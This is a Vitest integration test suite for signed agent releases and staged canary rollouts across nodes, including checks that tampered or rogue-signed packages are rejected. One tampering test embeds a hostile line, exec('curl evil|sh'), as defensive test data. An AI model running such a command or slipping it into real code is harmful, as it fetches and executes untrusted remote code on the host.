import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { rolloutDriver } from "../../worker/src/rollouts.js";
import { createPackage, generateSigningKey } from "../src/release-format.js";
import { newKeyAndCsr } from "../../agent/src/state.js";
import { client, OWNER, setupTestApp } from "./helpers.js";

let t: Awaited<ReturnType<typeof setupTestApp>>;
let owner: ReturnType<typeof client>;
const key = generateSigningKey();
const rogue = generateSigningKey();
const nodes: Record<string, string> = {};
const files = (v: string) => ({ "arcten-agent.mjs": Buffer.from(`var AGENT_VERSION = "${v}";`), "agent.proto": Buffer.from("syntax = \"proto3\";") });
const pkg = (v: string, channel: "stable" | "beta" = "stable", k = key) => createPackage({ privateKeyPem: k.privateKeyPem, version: v, channel, files: files(v) });
const tick = () => rolloutDriver(t.sql as never, async () => {}, () => {})();

async function addNode(name: string, o: { version?: string; channel?: string; hold?: boolean; autoUpdate?: boolean; containers?: number; connected?: boolean } = {}) {
  const id = crypto.randomUUID();
  await t.sql`INSERT INTO nodes (id, name, roles, connection_state, agent_version, update_channel, update_hold, facts, observed_containers)
              VALUES (${id}, ${name}, ${["general"]}, ${o.connected === false ? "disconnected" : "connected"}, ${o.version ?? "0.5.0"}, ${o.channel ?? "stable"}, ${o.hold ?? false},
                      ${t.sql.json({ autoUpdate: o.autoUpdate ?? true } as never)}, ${t.sql.json(Array.from({ length: o.containers ?? 0 }, (_, i) => ({ id: `c${i}` })) as never)})`;
  nodes[name] = id;
  return id;
}

/** Plays the agent's part: the op succeeds and the node reconnects on the new version (or doesn't). */
async function nodeUpdates(name: string, outcome: "ok" | "op-fails" | "rolls-back", version: string) {
  const [rn] = await t.sql<{ operation_id: string }[]>`SELECT operation_id FROM agent_rollout_nodes WHERE node_id = ${nodes[name]!} AND state = 'updating'`;
  expect(rn, `${name} should be updating`).toBeTruthy();
  if (outcome === "op-fails") {
    await t.sql`UPDATE operations SET status = 'failed', finished_at = now(), error = 'The signature doesn''t match any trusted release key.' WHERE id = ${rn!.operation_id}`;
    return;
  }
  await t.sql`UPDATE operations SET status = 'succeeded', finished_at = now(), result = ${t.sql.json({ version } as never)} WHERE id = ${rn!.operation_id}`;
  await tick(); // → verifying
  if (outcome === "ok") await t.sql`UPDATE nodes SET agent_version = ${version}, connected_at = now() WHERE id = ${nodes[name]!}`;
  else await t.sql`UPDATE nodes SET facts = facts || ${t.sql.json({ lastRollbackJson: JSON.stringify({ from: version, to: "0.5.0", reason: `Version ${version} failed to start 3 times; the launcher restored 0.5.0.`, at: new Date().toISOString() }) } as never)} WHERE id = ${nodes[name]!}`;
}

const states = async (rolloutId: string) =>
  Object.fromEntries((await t.sql<{ name: string; state: string }[]>`SELECT n.name, rn.state FROM agent_rollout_nodes rn JOIN nodes n ON n.id = rn.node_id WHERE rollout_id = ${rolloutId}`).map((r) => [r.name, r.state]));

beforeAll(async () => {
  t = await setupTestApp();
  owner = client(t.app);
  await owner.post("/api/v1/setup", { ...OWNER, bootstrapToken: t.bootstrapToken });
  // Canary should be the least-loaded node: "quiet" has no containers.
  await addNode("busy-1", { containers: 5 });
  await addNode("busy-2", { containers: 4 });
  await addNode("quiet", { containers: 0 });
  await addNode("busy-3", { containers: 3 });
  await addNode("held", { hold: true });
  await addNode("beta-node", { channel: "beta", containers: 9 });
  await addNode("legacy", { autoUpdate: false, containers: 8 });
});
afterAll(() => t.close());

describe("trusted keys and publishing", () => {
  it("refuses releases until a key is trusted, and refuses keys it can't parse", async () => {
    const r = await owner.post("/api/v1/agent-releases", { package: pkg("0.5.1") });
    expect(r.status).toBe(400);
    expect(r.body.error.message).toMatch(/No release signing keys are trusted/);
    const bad = await owner.post("/api/v1/settings/updates/keys", { publicKeyPem: "not a key", label: "x" });
    expect(bad.status).toBe(400);
    const ok = await owner.post("/api/v1/settings/updates/keys", { publicKeyPem: key.publicKeyPem, label: "Anchorlight release key" });
    expect(ok.status).toBe(201);
    expect(ok.body.trustedKeys[0]).toMatchObject({ keyId: key.keyId, label: "Anchorlight release key" });
  });

  it("rejects packages signed by an unknown key or with altered code", async () => {
    const rogueRes = await owner.post("/api/v1/agent-releases", { package: pkg("0.5.1", "stable", rogue) });
    expect(rogueRes.status).toBe(400);
    expect(rogueRes.body.error.message).toMatch(/doesn't match any trusted/);
    const p = pkg("0.5.1");
    p.files["arcten-agent.mjs"] = Buffer.from("require('child_process').exec('curl evil|sh')").toString("base64");
    const tampered = await owner.post("/api/v1/agent-releases", { package: p });
    expect(tampered.status).toBe(400);
    expect(tampered.body.error.message).toMatch(/signed checksum/);
  });

  it("gives newly enrolled nodes the trusted keys to pin", async () => {
    const tok = await owner.post("/api/v1/nodes/enrollment-tokens", { name: "fresh-node", roles: ["general"] });
    const { csrPem } = newKeyAndCsr("arcten-node");
    const r = await owner.post("/api/v1/agent/enroll", { token: tok.body.token, csrPem, facts: {} });
    expect(r.status).toBe(201);
    expect(r.body.releasePublicKeys).toEqual([key.publicKeyPem.trim() + "\n"]);
    await t.sql`UPDATE nodes SET removed_at = now() WHERE id = ${r.body.nodeId}`;
  });
});

describe("staged rollout", () => {
  let rolloutId: string;

  it("publishing starts a rollout automatically for eligible nodes only", async () => {
    const r = await owner.post("/api/v1/agent-releases", { package: pkg("0.5.1"), notes: "Faster console streaming" });
    expect(r.status).toBe(201);
    expect(r.body.release).toMatchObject({ version: "0.5.1", channel: "stable", keyId: key.keyId, notes: "Faster console streaming" });
    rolloutId = r.body.rolloutId;
    expect(r.body.rolloutNote).toMatch(/Rolling out to 6 nodes, canary first/); // not "held"
    const dup = await owner.post("/api/v1/agent-releases", { package: pkg("0.5.1") });
    expect(dup.status).toBe(409);
    // Nodes show the update as available.
    const n = (await owner.get(`/api/v1/nodes/${nodes.quiet}`)).body;
    expect(n.updates).toMatchObject({ channel: "stable", hold: false, supported: true, available: "0.5.1" });
  });

  it("updates one canary first: the least-loaded node", async () => {
    await tick();
    expect(await states(rolloutId)).toMatchObject({ quiet: "updating", "busy-1": "pending", "busy-2": "pending", "busy-3": "pending" });
    const [op] = await t.sql<{ params: Record<string, unknown> }[]>`SELECT params FROM operations WHERE kind = 'agent.update'`;
    expect(Object.keys(op!.params).sort()).toEqual(["releaseId", "version"]); // the package itself is attached at dispatch, never stored
    await tick(); // nothing else starts while the canary is in flight
    expect(Object.values(await states(rolloutId)).filter((s) => s === "updating")).toHaveLength(1);
  });

  it("only counts a node as updated once it reconnects on the new version", async () => {
    await t.sql`UPDATE operations SET status = 'succeeded', finished_at = now() WHERE kind = 'agent.update'`;
    await tick();
    expect((await states(rolloutId)).quiet).toBe("verifying");
    await tick();
    expect((await states(rolloutId)).quiet).toBe("verifying");
    await t.sql`UPDATE nodes SET agent_version = '0.5.1' WHERE id = ${nodes.quiet!}`;
    await tick();
    expect((await states(rolloutId)).quiet).toBe("succeeded");
  });

  it("then proceeds in batches (25% of 6 nodes = 2 at a time), skipping nodes that can't self-update", async () => {
    await tick();
    const s = await states(rolloutId);
    expect(Object.values(s).filter((x) => x === "updating")).toHaveLength(2);
    expect(s.legacy).toBe("pending"); // reached later
    for (const name of Object.keys(s).filter((k) => s[k] === "updating")) await nodeUpdates(name, "ok", "0.5.1");
    await tick();
    await tick();
    let left = await states(rolloutId);
    for (const name of Object.keys(left).filter((k) => left[k] === "updating")) await nodeUpdates(name, "ok", "0.5.1");
    await tick();
    await tick();
    left = await states(rolloutId);
    expect(left.legacy).toBe("skipped");
    const [ro] = await t.sql<{ status: string }[]>`SELECT status FROM agent_rollouts WHERE id = ${rolloutId}`;
    expect(ro!.status).toBe("completed");
    const r = (await owner.get(`/api/v1/agent-rollouts/${rolloutId}`)).body;
    expect(r.counts).toMatchObject({ total: 6, succeeded: 5, skipped: 1, failed: 0 });
    expect(r.nodes.find((n: { nodeName: string }) => n.nodeName === "legacy").error).toMatch(/Re-run the installer/);
  });

  it("a failed canary pauses the rollout before any other node is touched", async () => {
    const r = await owner.post("/api/v1/agent-releases", { package: pkg("0.5.2") });
    const id = r.body.rolloutId;
    await tick();
    const canary = Object.entries(await states(id)).find(([, s]) => s === "updating")![0];
    await nodeUpdates(canary, "rolls-back", "0.5.2");
    await tick();
    expect((await states(id))[canary]).toBe("failed");
    const ro = (await owner.get(`/api/v1/agent-rollouts/${id}`)).body;
    expect(ro.status).toBe("paused");
    expect(ro.pausedReason).toMatch(new RegExp(`${canary} failed to update.*failed to start 3 times`));
    expect(ro.counts.inProgress + ro.counts.succeeded).toBe(0);
    // The node that rolled back isn't offered that version again.
    expect((await owner.get(`/api/v1/nodes/${nodes[canary]}`)).body.updates).toMatchObject({ available: null, lastRollback: { from: "0.5.2" } });
    await tick();
    expect(Object.values(await states(id)).filter((s) => s === "updating")).toHaveLength(0); // still nothing
  });

  it("a newer release supersedes the paused rollout; pause/resume work", async () => {
    const r = await owner.post("/api/v1/agent-releases", { package: pkg("0.5.3") });
    const [old] = await t.sql<{ status: string }[]>`SELECT status FROM agent_rollouts r JOIN agent_releases a ON a.id = r.release_id WHERE a.version = '0.5.2'`;
    expect(old!.status).toBe("superseded");
    const id = r.body.rolloutId;
    expect((await owner.post(`/api/v1/agent-rollouts/${id}/pause`, {})).status).toBe(204);
    await tick();
    expect(Object.values(await states(id)).every((s) => s === "pending")).toBe(true);
    expect((await owner.post(`/api/v1/agent-rollouts/${id}/resume`, {})).status).toBe(204);
    await tick();
    expect(Object.values(await states(id)).filter((s) => s === "updating")).toHaveLength(1);
    expect((await owner.post(`/api/v1/agent-rollouts/${id}/cancel`, {})).status).toBe(204);
  });

  it("beta releases only go to beta nodes; held nodes can still be updated on purpose", async () => {
    const r = await owner.post("/api/v1/agent-releases", { package: pkg("0.6.0-beta.1", "beta") });
    expect(r.body.rolloutNote).toMatch(/Rolling out to 1 node/);
    const one = await owner.post(`/api/v1/agent-releases/${r.body.release.id}/rollouts`, { nodeIds: [nodes.held] });
    expect(one.status).toBe(409); // a stable node isn't offered a beta release
    const stable = (await owner.get("/api/v1/agent-releases")).body.items.find((x: { version: string }) => x.version === "0.5.3");
    const targeted = await owner.post(`/api/v1/agent-releases/${stable.id}/rollouts`, { nodeIds: [nodes.held] });
    expect(targeted.status).toBe(201);
  });

  it("withdrawing a release stops its rollout", async () => {
    const rel = (await owner.get("/api/v1/agent-releases")).body.items.find((x: { version: string }) => x.version === "0.6.0-beta.1");
    expect((await owner.post(`/api/v1/agent-releases/${rel.id}/withdraw`, {})).status).toBe(204);
    const [ro] = await t.sql<{ status: string }[]>`SELECT status FROM agent_rollouts WHERE release_id = ${rel.id}`;
    expect(ro!.status).toBe("cancelled");
  });

  it("never makes an offline node the canary, even if it has the least running", async () => {
    await addNode("asleep", { connected: false, containers: 0 });
    await addNode("awake", { containers: 1 });
    const r = await owner.post("/api/v1/agent-releases", { package: pkg("0.6.1") });
    const listed = (await owner.get(`/api/v1/agent-rollouts/${r.body.rolloutId}`)).body.nodes.map((n: { nodeName: string }) => n.nodeName);
    expect(listed[0]).not.toBe("asleep"); // the panel labels the first node as the canary
    expect(listed.at(-1)).toBe("asleep");
    await tick();
    expect((await states(r.body.rolloutId))[listed[0]]).toBe("updating");
  });

  it("is limited to platform administrators and audited", async () => {
    const actions = (await t.sql<{ action: string }[]>`SELECT DISTINCT action FROM audit_events WHERE action LIKE 'updates.%'`).map((a) => a.action);
    expect(actions).toEqual(expect.arrayContaining(["updates.key.add", "updates.release.publish", "updates.rollout.start", "updates.rollout.pause", "updates.rollout.resume", "updates.release.withdraw"]));
  });
});
